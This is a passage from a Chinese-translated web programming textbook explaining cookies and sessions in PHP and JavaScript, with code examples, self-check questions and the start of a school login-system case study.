其他浏览器以类似方式管理Cookie，并提供相同的查看或删除功能。在Web上搜索有关您特定浏览器的信息。

如果您浏览自己的Cookie，首先可能会让您惊讶的是它们的数量之多。“这些网站都是哪些，为什么我不记得访问过它们？”您不认识的许多网站可能是广告商，它们在您访问的网站上展示了横幅广告。

## 自我检查

- 1. 什么是Cookie，Cookie在Web编程中为什么有用？
- 2. 列出网站上Cookie的三种主要用途。
- 3. 描述Cookie在Web服务器和客户端之间是如何交换的。
- 4. Cookie可以传播病毒吗？为什么或为什么不？
- 5. 什么是跟踪Cookie？为什么有些用户不喜欢它们？
- 6. 会话Cookie和持久性Cookie有什么区别？

## 14.2 使用Cookie进行编程

既然我们已经讨论了什么是Cookie以及它们通常如何使用，我们将深入探讨实际编程一个利用Cookie的网页的核心内容。您可以编写与服务器端（例如使用PHP等语言）和客户端（在JavaScript中）的Cookie进行交互的代码。我们将在本节中探讨这两种方法。

### 14.2.1 PHP中的Cookie

| 函数 | 描述 |
| :--- | :--- |
| setcookie(name, value) | 设置一个带有给定名称的Cookie，存储给定的值，以发送到客户端并由客户端用于未来的页面请求；默认情况下，Cookie将在用户的浏览器关闭时过期 |
| setcookie(name, value, expire) | 可选的expire参数指示应删除Cookie的秒数；设置为0表示会话Cookie（等同于省略）；传递负的expire值以删除Cookie |
| setrawcookie(name, value, expire) | 等同于setcookie，但在发送前不对Cookie的值进行URL编码（很少使用） |

表14.1 PHP的Cookie函数

在PHP中设置Cookie相对简单。这是通过调用全局函数setcookie完成的，该函数接受Cookie名称和要存储的值作为参数（均为字符串）。默认情况下，Cookie将被创建为会话Cookie，这意味着浏览器会临时保留它，直到当前用户会话结束且浏览器关闭，然后将其丢弃。示例14.1演示了对setcookie的各种调用。

如果您想要一个持久性Cookie，可以传递第三个参数，指示应删除Cookie的时间。要传递的时间是表示自1970年1月1日纪元以来经过的秒数的整数。要指示未来的某个特定时间点，首先调用PHP的time函数来获取表示从1970年1月1日到现在的秒数的整数，然后向该数字添加适当的秒数。如果将0作为过期时间传递，则等同于不传递值；您将得到一个会话Cookie。要删除现有Cookie，请调用setcookie并传递该Cookie的名称、您喜欢的任何值以及负的过期时间。

```
setcookie("heroname", "Lancelot");            # session cookies
setcookie("quest", "To seek the Holy Grail");
$expire = time() + 60 * 60 * 24 * 7;                # a persistent cookie, expiring
setcookie("favoritecolor", "blue", $expire);   # one week from now
setcookie("swallowvelocity", "", -1);          # deleting a cookie
```

示例14.1 在PHP中设置Cookie

由于HTTP协议及其头部的限制，您必须在PHP文件中尽早调用setcookie，在生成任何HTML输出之前。这不仅包括页面主体，还包括<html>标签、<head>部分，甚至任何打印的空白。决定您需要设置哪些Cookie（如果有），并在PHP代码的开头这样做，然后再从PHP模式切换到HTML输出模式。

setcookie函会在幕后为您完成一些工作，例如在发送和接收Cookie值时自动进行URL编码和解码。请回顾，客户端和服务器之间发送的所有数据都以编码形式发送，其中一些字符被替换为较长的转义序列，例如&符号的%26。这通常是一件好事。对于那些不希望自动进行URL编码和解码的罕见情况，还有一个setrawcookie函数。然而，在我们的所有示例中，我们都会进行编码，并且很少在代码中使用setrawcookie；因此我们不会在此进一步讨论setrawcookie。

一旦您设置了Cookie并将页面发送回用户，该Cookie（很可能）会在未来的页面请求中由客户端返回到您的服务器。为了检查Cookie的值，PHP没有与setcookie对应的getcookie函数，而是使用名为$_COOKIE的超全局关联数组来保存所有当前Cookie。与$_GET和$_POST一样，该数组的键是作为字符串的Cookie名称。示例14.2演示了从该数组检索值的一般语法。

### 示例14.2 访问$_COOKIE数组中Cookie的语法模板

例如，如果我们设置了前一个示例中的三个Cookie，我们可以将它们作为页面输出的一部分使用。您需要小心，不要假设全局数组中存在任何特定的Cookie值，因为这可能是用户第一次访问该页面（因此Cookie尚未发送回来），或者他们的浏览器可能已禁用Cookie。请记住，调用setcookie不会导致任何内容出现在您正在准备生成的当前页面的$_COOKIE中；但下次用户请求同一页面或您网站上的另一个页面时，您将收到这些Cookie。您可以使用isset函数来检查特定Cookie是否存在，就像您使用$_GET和$_POST所做的那样。示例14.3演示了使用示例14.1中的Cookie，以及用户在首次访问后一周内返回网站时出现的页面。

```
<?php
if (isset($_COOKIE["heroname"]) && isset($_COOKIE["quest"])) {
?>
<p>Welcome back to this great site, <?= $_COOKIE["heroname"] ?>!
We wish you luck on your quest: "<?= $_COOKIE["quest"] ?>"!</p>
<?php
} else {
?>
<p>Welcome, new user! Welcome to our site.
What is your name? ...</p>
<?php } ?>
```

欢迎回来，这个很棒的网站，Lancelot！我们祝你在你的任务中好运：“寻找圣杯！”

### 示例14.3 在PHP中检查和使用Cookie

请注意，虽然直接向$_COOKIE赋予新值是合法的，但这样做基本上没有效果；它不会实际更改发送回客户端的Cookie。如果您想要添加、修改或删除现有Cookie，必须通过setcookie来完成。

如果您希望数据在浏览器关闭后仍然保留，持久性Cookie很有用。例如，假设您的在线商店想要向随机选定的访问者提供偶尔的10美元优惠券。但您希望优惠券具有时效性并在一小时后过期，以 en



鼓励用户快速进行冲动购买。当客户被选中时，您可以在客户的浏览器中设置一个1小时过期的持久Cookie来实现此目的。示例14.4展示了一个简单的示例。（请注意，此示例并不十分健壮；一个狡猾的用户可以反复重新加载页面数千次，直到获得优惠券。但大体思路是存在的。）

```
# randomly give roughly every 1000th visitor a coupon
if (rand(1, 1000) == 1000) {
    $one_hour_from_now = time() + 60 * 60;    # expire 1 hour from now
    setcookie("couponnumber", "389752", $one_hour_from_now);
    setcookie("couponvalue", "10.00", $one_hour_from_now);
    ...
}
```

### 示例 14.4 设置持久 Cookie

| 函数 | 描述 |
|---|---|
| date("format string", timestamp) | 以给定格式返回表示给定日期/时间戳的字符串（有关格式字符串语法的更多信息，请参阅 php.net/date） |
| strtotime(string) | 尝试将格式化的日期字符串转换为时间戳（自1970年1月1日以来的秒数）并返回 |
| time() | 以整数形式返回自1970年1月1日以来的秒数 |

我们之前没有在PHP中讨论太多关于日期处理的内容，但现在我们正在计算Cookie过期的时间和日期，您可能会想要这样做。PHP中日期和时间的完整讨论超出了本章的范围，但最重要的函数是PHP的date函数，它接受两个参数：一个表示日期格式化方式的字符串，以及一个用于格式化的时间戳的整数（自1970年1月1日以来的秒数）。

示例14.5是使用date函数格式化和显示日期的简短演示。代码中最不寻常的部分是日期格式字符串 "l g:i A"。这是一种简洁的方式，表示我们想要显示星期几（本例中为星期日），然后是小时、冒号、分钟和AM/PM指示符。格式化代码和选项太多，无法在此全部列出，但您可以通过查阅php.net上date函数的文档来了解如何包含或排除日期的特定部分，该文档包含一个列出所有可能选项的大表格。在浏览器中输入的完整链接是 php.net/date。

```
<?php
$one_hour_from_now = time() + 60 * 60;
$datestr = date("l g:i A", $one_hour_from_now);
?>
<p>Congratulations, lucky winner!</p>
You have been randomly selected to receive a $10-off coupon!
Your coupon expires in one hour: <?= $datestr ?>.</p>
```

恭喜，幸运的获奖者！您已被随机选中获得一张10美元的优惠券！您的优惠券将在一小时后过期：星期日 下午6:22。

### 示例 14.5 显示日期（在星期日下午5:14运行时）

## 14.2.2 JavaScript 中的 Cookie

虽然Cookie的创建和操作通常由Web服务器完成，但在浏览器中运行的JavaScript代码中也可以创建Cookie。通常，当Cookie的目的是记住仅对客户端有用的页面状态信息时，就会这样做，例如给定的复选框是否被选中，或特定文本字段中输入了什么值。

要在JavaScript代码中与Cookie交互，请使用全局DOM对象document.cookie。这是一个非常特殊的对象，其行为与其他JavaScript对象不一致。在某些方面，这个对象表现得像是一个字符串。您可以通过以"名称=值"格式将新字符串值赋给document.cookie来设置特定的Cookie。示例14.6显示了语法。

```
```
// set a cookie (with or without expiration date)
document.cookie = "name=value";
document.cookie = "name=value; expires=date";

// delete a cookie
document.cookie = "name=value; expires=Thu, 01-Jan-1970 00:00:01 GMT";
```

### 示例 14.6 在JavaScript中设置和删除Cookie的语法模板

但是，当我们向document.cookie赋值时，发生的事情并不真正是通常意义上的变量赋值。我们认为赋值语句是替换旧值；在这种情况下，赋值Cookie更像是向集合中添加一个Cookie。进行此类赋值时，它不会替换或删除任何其他Cookie。例如，如果您执行示例14.7中显示的三个赋值，它实际上会设置三个不同的Cookie。如果您随后检查document.cookie的内容，它将显示之前设置的所有Cookie，并用分号分隔。

```
document.cookie = "firstname=Barney";
document.cookie = "lastname=Rubble";
document.cookie = "city=Bedrock";
alert(document.cookie) // "firstname=Barney; lastname=Rubble; city=Bedrock"
```

### 示例 14.7 设置三个JavaScript Cookie

总而言之，document.cookie是DOM中的一个奇怪的黑客技巧，其行为不符合常规。您可能会认为，如果将document.cookie设置为null或空字符串""，它会从当前页面中删除Cookie。但事实并非如此；此类代码无效。要删除特定的Cookie，必须使用过去的过期日期重新分配该Cookie的名称=值对，如示例14.6末尾所示。

不幸的是，如果您想检索之前设置的Cookie的值，没有简单的方法可以做到这一点。您必须获取document.cookie的字符串内容，然后按分号和等号将其拆分，以查看每个单独的Cookie。（总之，这是谁设计的？）示例14.8演示了一个函数，用于拆分前一个示例中设置的Cookie，并将它们的值存储到关联数组中，键为Cookie名称，值为Cookie值。

```
```
// Returns all of the current page's cookies as an associative array.
function getAllCookies() {
  // e.g. document.cookie = "firstname=Barney; lastname=Rubble; city=Bedrock"
  var pairs = document.cookie.split("; "); // ["firstname=Barney", ...]
  var cookies = [];
  for (var i = 0; i < pairs.length; i++) {
    var pair = pairs[i].split("="); // e.g. ["firstname", "Barney"]
    cookies[pair[0]] = pair[1]; // cookies["firstname"] = "Barney";
  }
  return cookies;
}
...
var cookies = getAllCookies();
alert(cookies["lastname"]); // Rubble
alert(cookies["city"]); // Bedrock
```

### 示例 14.8 检索和检查Cookie值

## 14.2.3 JavaScript Cookie库

本教材的作者认为在JavaScript中管理Cookie过于笨拙。一些JavaScript库提供了功能，使Cookie管理更加容易。我们编写了自己的小型库Cookie.js，它提供了用于Cookie操作的简单函数。您可以在我们教材网站webstepbook.com的补充页面上找到此库。表14.3列出了该库中的函数。

| 函数 | 描述 |
| :--- | :--- |
| Cookie.clear(); | 删除当前页面上的所有 Cookie |
| Cookie.exists("name") | 如果当前页面有给定的 Cookie，则返回 true |
| Cookie.get("name") | 返回给定 Cookie 的值；如果缺失则返回 null |
| Cookie.remember(element); Cookie.remember(element, "name"); | 记住给定表单控件 DOM 元素的状态（例如，它是否被选中，或其中输入了什么文本）；可以传递可选的 Cookie 名称来记住此信息，或者会自动创建一个 |
| Cookie.remove("name"); | 从当前页面删除给定的 Cookie |
| Cookie.set("name", "value"); Cookie.set("name", "value", expire); | 将给定的 Cookie 设置为给定的值；您可以传递一个可选整数，表示 Cookie 应在多少天后过期（默认 = 会话 Cookie） |
| Cookie.toArray() | 将页面中的所有 Cookie 作为关联数组返回 |
| Cookie.toArrayNames() | 将页面中的所有 Cookie 名称作为数组返回 |

### 表 14.3 作者提供的 Cookie.js 库函数

示例14.9中的代码与之前示例中的代码类似，但使用了Cookie.js库。我们认为，与标准JavaScript Cookie操作相比，此代码更易于阅读和编写。





```
Cookie.set("firstname", "Barney");
Cookie.set("lastname", "Rubble");
Cookie.set("city", "Bedrock");
...
alert(Cookie.get("lastname")); // Rubble
alert(Cookie.get("city")); // Bedrock
Cookie.remove("firstname");
alert(Cookie.exists("firstname")); // false
```

## 示例 14.9 使用作者提供的 Cookie.js 库

我们使用 JavaScript Cookie 最常见的场景是记住表单控件之前设置的值。为了方便这种常见用例，Cookie.js 库提供了一个功能，你可以要求它“记住”页面上任何表单控件的状态。它会创建一个 Cookie 来记住该控件是否被选中/选定、其中输入了什么文本等。这是让 HTML 表单记住用户上次访问时输入内容的简便方法。你可以传递一个显式的 Cookie 名称来记住状态，也可以让 Cookie.js 通过查看表单控件的 name 或 id 属性并基于此生成名称，为你创建一个 Cookie 名称。

示例 14.10 展示了一个带有两个控件的 HTML 表单，以及一段告诉 Cookie.js 记住这些控件状态的 JavaScript 代码。其思路是，如果用户在控件中输入或选中了任何值，然后退出页面并稍后返回，这些控件仍将保留上次访问时的文本或选中状态。许多用户觉得这种记忆功能很方便。

```
<form>
User name: <input id="username" name="username" type="text" />
Admin? <input id="admin" name="admin" type="checkbox" />
</form>
```

```
window.onload = function() {
Cookie.remember(document.getElementById("username"));
Cookie.remember(document.getElementById("admin"));
};
```

![](img/b9238616310716971170a44e5b96fc70_568_0.png)

## 示例 14.10 使用 Cookie.js 记住表单元素的状态

为了让事情更加简单，如果你将任何表单控件（或包含表单控件的块级元素，如 div 或 form）的 class 属性指定为 "remember"，那么 Cookie.js 会自动为这些表单控件调用 remember。这很好，因为这意味着你可以在不编写自己的 JavaScript 代码文件的情况下使用 Cookie.js。示例 14.11 演示了这一点。

```
<form class="remember">
User name: <input id="username" name="username" type="text" />
Admin? <input id="admin" name="admin" type="checkbox" />
</form>
```

## 示例 14.11 使用 remember 类记住表单元素的状态

## 自我检查

- 7. 在 PHP 中，如何检查给定的 Cookie 是否存在？

- 8. 在 PHP 中用于设置和删除 Cookie 的这段代码有什么问题？

```
$_COOKIE["username"] = "Frodo"; # set cookie
$_COOKIE["password"] = NULL; # delete cookie
```

- 9. 在 PHP 中，删除名为 "password" 的 Cookie 的正确命令是什么？

- 10. 在执行以下两条 JavaScript 语句后，document.cookie 的值将是多少？假设在此代码之前未设置任何 Cookie。

```
document.cookie = "gender=F";
document.cookie = "age=24";
```

- 11. 以下代码试图删除当前页面的所有 Cookie。为什么它会失败？

```
document.cookie = ""; // delete all cookies (?)
```

- 12. 在 JavaScript 中，删除名为 "password" 的 Cookie 的正确命令是什么？

## 14.3 会话

Cookie 非常有用，但它们也带来了一些烦恼和局限性。Cookie 最突出的局限性在于，它们依赖浏览器忠实地与服务器来回发送数据。一般来说，浏览器不应该也不能被信任来存储任何重要数据，因为用户可能会清除自己的 Cookie，或者编辑它们以篡改数据。以下是 Cookie 的一些局限性：

- Cookie 只能存储少量文本数据；在发送的数据超过最大允许的 HTTP 头部大小并导致整个请求失败之前，存在最大总 Cookie 大小限制。
- 如果在 Cookie 中存储了大量信息，它们会占用大量带宽，因为这些信息会在每次向网站发送请求时来回传输。
- Cookie 依赖于信任浏览器会原样发回信息。恶意或出错的浏览器或用户可能会删除、损坏或篡改 Cookie 数据。
- 除非 Web 服务器是安全的加密站点，否则 Cookie 的内容会以明文格式在 Web 上传输，因此同一网络上的其他人可能会读取它们。这可能允许潜在攻击者窃取包含敏感信息的 Cookie 数据。

出于这些及其他原因，需要一个更复杂的整体系统。请回顾，大多数 Cookie 使用的根本动机是保留用户在一段时间内与特定网站交互的“记忆”。一般来说，这种交互的时间长度相对较短，包括一次连续会话中的多个页面请求。从一个客户端到服务器的一组相关页面请求的这个抽象概念称为会话。

我们使用 Cookie 真正的问题是数据存储在客户端机器上。一个更强大的系统会将数据存储在 Web 服务器本身上，在每次页面请求时记住该客户端。用户名和密码等敏感信息无论如何都应该存储在服务器上，而不是存储在发送到每个客户端的 Cookie 中。这种系统唯一的问题是，没有 Cookie，Cookie 实际上无法区分哪个用户是哪个。

会话

客户端到服务器在短时间内的一系列相关页面请求。

大多数现代服务器端 Web 编程语言（如 PHP）都采用了一种系统，使用客户端 Cookie 和服务器端保存数据的混合方法来实现对会话数据的支持。在本节中，我们将讨论会话的工作原理、实现方式，以及如何在 PHP 中使用会话进行编程。

## 14.3.1 会话的生命周期

在大多数提供会话支持的服务器端编程语言中，服务器会在客户端上设置一个包含名为会话 ID 编号的单一信息的 Cookie。每个客户端都会获得一个唯一的会话 ID。会话 ID 在每次页面请求时从客户端发送到服务器。会话 ID 是一个查找键，帮助服务器查找与该特定客户端及其当前会话相关联的已保存信息。服务器端会话数据存储就像一个大型关联数组，以会话 ID 为键，维护每个用户当前会话的数据。它有点像服务器端的一组 Cookie。

建立会话时客户端与服务器之间的基本通信如下：

- 客户端到达网站并请求其第一个页面。（或者，也许它请求一个会导致服务器决定启动会话的页面，例如提交登录表单。）
- 服务器为该用户创建一个唯一的会话 ID。服务器还会将希望与该用户关联的任何数据保存到其私有会话存储区中，例如其登录状态、权限级别、用户账户数据等，并以该会话 ID 为键。
- 服务器发回页面响应，并附带一个包含用户会话 ID 的 Cookie。（在 PHP 中，这些会话 ID Cookie 的名称类似于 PHPSESSID，尽管你不需要知道这一点才能在 PHP 中使用会话进行编程。）
- 在未来的页面请求中，用户会发回相同的会话 ID Cookie，服务器使用它来查找用户的关联数据。服务器会记住这是同一个用户，并可以显示自定义消息，例如“欢迎回来，Joe！”，等等。
- 最终，一旦用户使用该会话 ID 一段时间未请求任何页面，该 ID 就会超时，服务器会丢弃会话数据。（PHP 中会话的默认超时时间为 1440 秒（24 分钟），在此期间该用户没有页面活动。）

图 14.5 总结了上述建立会话的步骤。

![](img/b9238616310716971170a44e5b96fc70_571_0.png)

## 图 14.5 建立会话

以这种方式实现时，会话相对于 Cookie 提供了以下优势：

- 会话可以存储更多数据。客户端 Cookie 最多只能存储几千字节，但你可以毫无问题地存储大量会话数据。
- 会话节省带宽。当在 Cookie 中存储大量数据时，这些数据必须在每次页面请求时与服务器来回传输。使用会话时，每次请求只会来回传输会话 ID，这是一个相当小的整数。
- 会话数据更安全。虽然 Cookie 数据可能被第三方拦截和查看，但会话数据存储在服务器上，只要攻击者无法直接访问服务器的文件系统，通常就是安全的。

为了使该系统正常工作，会话 ID 必须是大的随机生成的数字，并且难以猜测。否则，一个恶意用户可能会猜到另一个用户的会话 ID，并可以像那个用户一样访问网站。幸运的是，现代语言中生成会话 ID 的系统相对难以破解。不过，会话并非没有安全风险。各种针对网站的攻击涉及多种试图获取用户会话 ID 编号的方法，以执行恶意操作。我们将在安全章节中更详细地讨论这一点。





### 14.3.2 PHP 中的会话

PHP 提供了多个用于管理会话的全局函数，如表 14.4 所示。最突出的函数是 session_start()，它为当前用户启动一个会话。要获得完全可用的会话，许多其他函数无需使用。session_start 函数必须在 PHP 脚本生成任何 HTML 输出之前调用。

| 函数 | 描述 |
| :--- | :--- |
| session_destroy() | 移除当前会话关联的所有数据 |
| session_id() | 返回当前会话的会话 ID 编号 |
| session_regenerate_id() session_regenerate_id(boolean) | 将当前会话 ID 替换为新 ID；如果传入 TRUE，还会擦除与旧 ID 关联的所有数据 |
| session_save_path() session_save_path("directory") | 获取/设置服务器上存储会话数据的文件夹名称（也可在 PHP.ini 中配置） |
| session_start() | 为当前客户端启动新会话；如果会话已在进行中，则无效 |
| session_status() | 返回当前服务器上是否启用或禁用会话支持的信息 |
| session_unset() | 释放当前注册的所有会话变量 |

表 14.4 PHP 会话函数

调用 session_start 时，会发生多种情况。服务器会查看客户端发送的当前 Cookie（如果有），以确定该用户是否已存在会话。如果不存在，会创建一个新的随机会话 ID，并为该会话设置会话数据存储。如果该用户已有会话，则会加载与该存储关联的任何数据以供使用。如果您的页面使用会话，则 session_start 应该是您在这些页面上调用的第一个函数。

启动会话后，PHP 会将与会话关联的数据存储在名为 $_SESSION 的超全局关联数组中。与 Cookie 和请求查询参数类似，该数组的键是会话变量名，与键关联的值是这些会话变量的值。其理念是：一旦启动会话，您就可以将任何数据存储到 $_SESSION 中，在后续页面视图中，您可以访问该数组，其内容仍然存在。这与 PHP 中普通变量的工作方式不同；$_SESSION 以外的变量会在当前页面请求完成后被丢弃，但存储在 $_SESSION 中的数据会在多次页面视图中持续存在。示例 14.12 展示了添加、删除和检查会话变量的语法。

```
$_SESSION["name"] = value;      # store a session variable
$_SESSION["name"]               # access a session variable
if (isset($_SESSION["name"])) { ... }   # check existence of session variable
unset($_SESSION["name"]);       # delete a session variable
```

示例 14.12 PHP 中访问会话数据的语法模板

请记住，服务器上的会话数据不是永久的。通常，在大约 24 分钟的不活动后，会话会超时。因此，$_SESSION 不是存储关于当前用户的任何重要永久服务器数据的唯一副本的地方。相反，应使用 $_SESSION 方便地访问当前会话中页面视图的临时数据，而对于任何更关键或长期存在的数据，请将其备份到服务器数据文件或数据库中。例如，如果用户创建新用户帐户，您可以使用会话变量来记住用户选择的用户名，但也应在 Users 数据库表中创建新记录，以便用户名在会话结束后不会消失。

有时您希望立即丢弃会话，而不是等待其超时，例如当会话记住登录信息且用户表示要注销时。要摆脱会话，请调用 session_destroy 以丢弃与会话关联的任何数据。如果您出于某种原因想要摆脱会话并立即开始新会话，则必须告诉 PHP 重新生成新的会话 ID。示例 14.13 演示了此过程。

```
session_destroy();      # delete current session
session_regenerate_id(TRUE); # reset to a new session ID for future sessions
session_start();        # start new session
```

### 示例 14.13 销毁会话并启动新会话

### 示例页面：强力动物

让我们看一个示例页面，该页面使用会话变量从动物列表中随机为访问者分配一个“强力动物”，并跟踪用户访问页面的次数。一旦用户被分配了随机强力动物，该动物在会话剩余时间内应保持与该用户关联。每次重新加载页面时，网站都应告诉用户他/她访问页面的次数。

我们将把用户的强力动物和页面浏览次数作为名为 "poweranimal" 和 "views" 的会话变量存储在 $_SESSION 全局数组中。在通过调用 session_start 告诉 PHP 启动会话后，我们将检查这些会话变量是否已设置。如果未设置，则知道这是用户第一次访问页面，因此我们将通过选择随机动物并将页面浏览次数设置为 1 来初始化变量。如果用户之前访问过页面，则会话变量已设置，因此我们不需要选择随机强力动物。我们可以直接使用该用户在之前页面视图中已选择的强力动物，并将用户的页面浏览次数加 1。示例 14.14 显示了此 PHP 代码。

```
<?php
$animals = array("beetle", "llama", "octopus", "rabbit", "squirrel", "yak");
session_start();

# check whether the user has ever visited the page before in this session
if (!isset($_SESSION["poweranimal"]) || !isset($_SESSION["views"])) {
  # new user; set up session data, choose random power animal
  $_SESSION["poweranimal"] = $animals[rand(0, count($animals) - 1)];
  $_SESSION["views"] = 1;
} else {
  $_SESSION["views"]++; # returning user
}
?>
```

### 示例 14.14 强力动物页面，初始 PHP 代码

使用此 PHP 代码的 HTML 内容将出现在同一文件中，紧跟在管理会话的 PHP 代码下方。我们将使用 PHP 表达式块将会话变量的值插入到 HTML 内容中。强力动物的名称将被打印，并用作显示每种动物图像的基础。（假设我们已在 PHP 文件所在的同一文件夹中设置好 beet.png、rabbit.png、llama.png 等文件。）用户第一次访问页面时，会作为新用户受到欢迎并显示其强力动物。在随后的页面重新加载时（通过按下浏览器的刷新按钮），网站会记住用户的强力动物，每次都显示相同的动物，并伴随该用户页面浏览次数的递增计数。示例 14.15 显示了 PHP 文件的 HTML 代码部分和两个页面输出。

```
<!DOCTYPE html>
<html>
<body>
<h1>Power Animal Finder</h1>
<?php if ($_SESSION["views"] == 1) { ?>
<p>Welcome to our site, new visitor!</p>
<?php } else { ?>
<p>Welcome back! This is your visit #<?= $_SESSION["views"] ?>.</p>
<?php } ?>
<p>Your power animal is the <?= $_SESSION["poweranimal"] ?>! </p>
<p><img src="<?= $_SESSION["poweranimal"] ?>.png" alt="power animal" /></p>
</body>
</html>
```

### 强力动物查找器

欢迎来到我们的网站，新访客！

你的强力动物是羊驼！

![](img/b9238616310716971170a44e5b96fc70_574_0.png)

### 强力动物查找器

欢迎回来！这是您的第 42 次访问。

你的强力动物是羊驼！

![](img/b9238616310716971170a44e5b96fc70_574_1.png)

示例 14.15 强力动物页面的 HTML 代码

现在假设我们想让用户能够重新开始，选择新的强力动物并将页面浏览次数重置为 1。用户可以通过删除 Cookie 或重新启动浏览器自己做到这一点，但这是一个笨拙的解决方案。让我们在页面上提供一个“重新开始”选项，让用户点击按钮来实现此类重置。

要实现重置功能，我们将在 HTML 内容末尾插入一个表单，该表单将自身提交回同一页面文件（表单标签上的空 action 属性可实现此目的）。表单将有一个“重新加载”按钮和一个“重新开始”复选框。示例 14.16 显示了其 HTML 代码。





```html
<p><img src="<?= $_SESSION["poweranimal"] ?>.png" alt="power animal" /></p>
<form action="">
<div><input type="submit" value="Reload" /></div>
<div><label><input type="checkbox" name="del" /> Start over?</label></div>
</form>
</body>
</html>
```

## 示例 14.16 带有重置表单的修改后的动力物 HTML 内容

我们可以修改页面开头的 PHP 代码，以检查用户是否提交了“开始重新开始”查询参数 del。如果是，我们将擦除用户的会话并启动一个新会话。我们已经编写的代码将看到会话变量已被清除且没有值，因此它将通过创建一个新的动力物并将页面浏览计数设置为 1 来重新开始。注意示例 14.17 显示将新 PHP 代码插入文件中，以及在检查复选框并提交表单以重置数据之前和之后的页面外观。注意将选择一个新的动力物，并且页面会将用户欢迎为新访问者。

```php
$animals = array("bee", "llama", "octopus", "rabbit", "squirrel", "yak");
session_start();

if (isset($_GET["del"])) {
    session_destroy(); # user submitted form back to erase data
    session_regenerate_id(TRUE);
    session_start(); # nuke old session and start a new session
}

# check whether the user has ever visited the page before in this session
if (!isset($_SESSION["poweranimal"]) || !isset($_SESSION["views"])) {
    ...
```

## 动力物查找器

欢迎回来！这是您的第 42 次访问。

您的动力物是羊驼！

![](img/b9238616310716971170a44e5b96fc70_575_0.png)

- 重新加载
- [ ] 重新开始？

## 动力物查找器

欢迎来到我们的网站，新访问者！

您的动力物是牦牛！

![](img/b9238616310716971170a44e5b96fc70_575_1.png)

- 重新加载
- [ ] 重新开始？

## 示例 14.17 修改后的动力物 PHP 代码以重置会话数据

## 会话的存储和管理方式

当在 PHP 中创建会话时，它会向客户端发送一个名为 PHPSESSID 的 cookie。客户端在未来的页面请求中应将此密钥返回给服务器。

存储在服务器 PHP 代码中的 $_SESSION 会话变量不会存储在客户端；会话的整个意义在于这些变量在服务器上维护。PHP 的实际实现将会话保存到服务器硬盘上的小文件中，每个用户会话一个文件。这些文件的位置在某种程度上取决于系统，但在 Linux 服务器上，它们通常存储在临时目录中，文件名较长，例如 /tmp/sess_fccl710719786987949c124。作为网站开发人员，您不需要知道会话文件确切存储在哪里，也不需要知道每个文件中包含的具体数据；当您调用 session_start 和其他提供的会话函数时，PHP 会为您管理这些。如果您的网站托管在共享服务器上，会话数据的位置可能与您相关，在这种情况下，您可能需要通过更改服务器的 PHP.ini 设置或调用 session_save_path 函数来更改会话数据存储目录。

对于接收大量流量的大型应用程序，有时会话数据需要存储在数据库或单个文件以外的其他位置。PHP 有一个名为 session_set_save_handler 的函数，允许您完全自定义会话数据的加载和存储方式。由于该函数的复杂性以及它仅在非常大的系统中才需要，我们不会在本教程中详细讨论此函数。如果您需要了解更多相关信息，请参阅 PHP 的文档。

服务器很难确切判断会话何时结束。理想情况下，当用户从网站注销时，会话应被显式关闭，例如通过调用 session_destroy。但许多用户不会显式注销网站；他们只是关闭浏览器或导航到其他页面。当用户关闭浏览器时，存储在客户端浏览器上的任何临时会话 cookie 都会被丢弃，但浏览器不会通知服务器它已经这样做了。在这些情况下，服务器必须尽力猜测会话何时变得过时或不再使用。

服务器上的会话数据文件存储了它们最近一次被访问或修改的时间信息。PHP 使用此信息来帮助判断哪些会话仍在活跃使用，哪些会话已过时。经过一定时间后，会话文件被视为超时并由 Web 服务器丢弃。您可以通过更改服务器的 PHP.ini 设置或使用 session_cache_expire 函数来更改会话被视为超时之前必须经过的时间长度，您可以在 PHP 在线文档中了解更多相关信息。

## 自我检查

- 13. Cookie 有哪两个缺点可以通过使用会话来改进？
- 14. 会话的实际数据存储在哪里？该机器如何找到特定用户的数据？
- 15. 会话 cookie 在被丢弃前持续多久？
- 16. 开始会话的 PHP 函数名称是什么？
- 17. PHP 在哪里存储其会话数据变量？如何设置、获取和删除一个？

## 14.4 案例研究：用户登录系统

在这个案例研究中，我们将构建一个基本的 Web 应用程序，允许用户登录以访问小学的成绩。我们将使用会话来实现用户登录功能。用户数据和其他重要站点数据将存储在数据库中。

（在大多数较大的 Web 应用程序中，开发人员不会从头开始编写用户登录系统。有几个有用的库可以帮助您实现用户帐户和登录。使用这些系统之一可能更好，因为它们是由了解登录安全问题的经验开发人员编写的。尽管如此，我们将探讨一个非常基本的登录系统可能的工作原理。）

网站上的每个页面都将有一个带有学校名称的通用标题和一个导航栏，以访问网站上的四个页面。

- 主页，index.php
- 登录 / 注销页面，user.php
- 成绩显示页面，grades.php（必须登录才能查看成绩）
- 教师显示页面，teachers.php（必须登录才能查看教师）

图 14.6 和图 14.7 分别显示了网站主页 index.php 和用户登录页面 user.php 的所需外观。

![](img/b9238616310716971170a44e5b96fc70_577_0.png)

图 14.6 所需的主页外观

![](img/b9238616310716971170a44e5b96fc70_577_1.png)

图 14.7 所需的登录页面外观

### 14.4.1 基本 HTML 和 CSS 内容

让我们先概述一下将出现在网站每个页面上的 HTML 和 CSS 内容。由于页面共享大量通用外观，我们将此内容放入名为 top.php、bottom.php 和 grades.css 的共享文件中，这些文件可以由网站上的每个页面包含。示例 14.18 显示了这三个文件的初始版本。我们通过给无序列表一个内联显示样式来使导航栏水平显示。

```html
<!DOCTYPE html>
<html>
<head>
<title>Springfield Elementary School</title>
<link href="grades.css" type="text/css" rel="stylesheet" />
</head>
<body>
<h1>Springfield Elementary Web Site</h1>
<ul id="navigation">
<li><a href="index.php">Main Page</a></li>
<li><a href="grades.php">Grades</a></li>
<li><a href="teachers.php">Teachers</a></li>
<li><a href="user.php">Log In/Out</a></li>
</ul>
<hr />
<p>Site design Copyright &copy; 2012 ScumCo.</p>
</body>
</html>
```

```css
#navigation li {
display: inline;
padding: 0.5em;
background-color: #ddd;
border: 3px outset gray;
margin: 1em 1em 2em 1em;
}
h1, #navigation, #flash {
text-align: center;
}
```

## 示例 14.18 top.php、bottom.php 和 grades.css 的初始内容

现在我们可以开始处理网站的四个主要页面中的每一个了。最简单的是主页 index.php。这个页面主要由通用的顶部和底部文件以及中间欢迎用户的一小段文本组成。示例 14.19 显示了该页面的完整内容。

```php
<?php include("top.php"); ?>
<h2>Welcome</h2>
<p>This page allows you to log in to Springfield Elementary and check your grades, view your teachers, etc.</p>
<?php include("bottom.php"); ?>
```

## 示例 14.19 index.php 的内容





## 14.4.2 用户登录页面

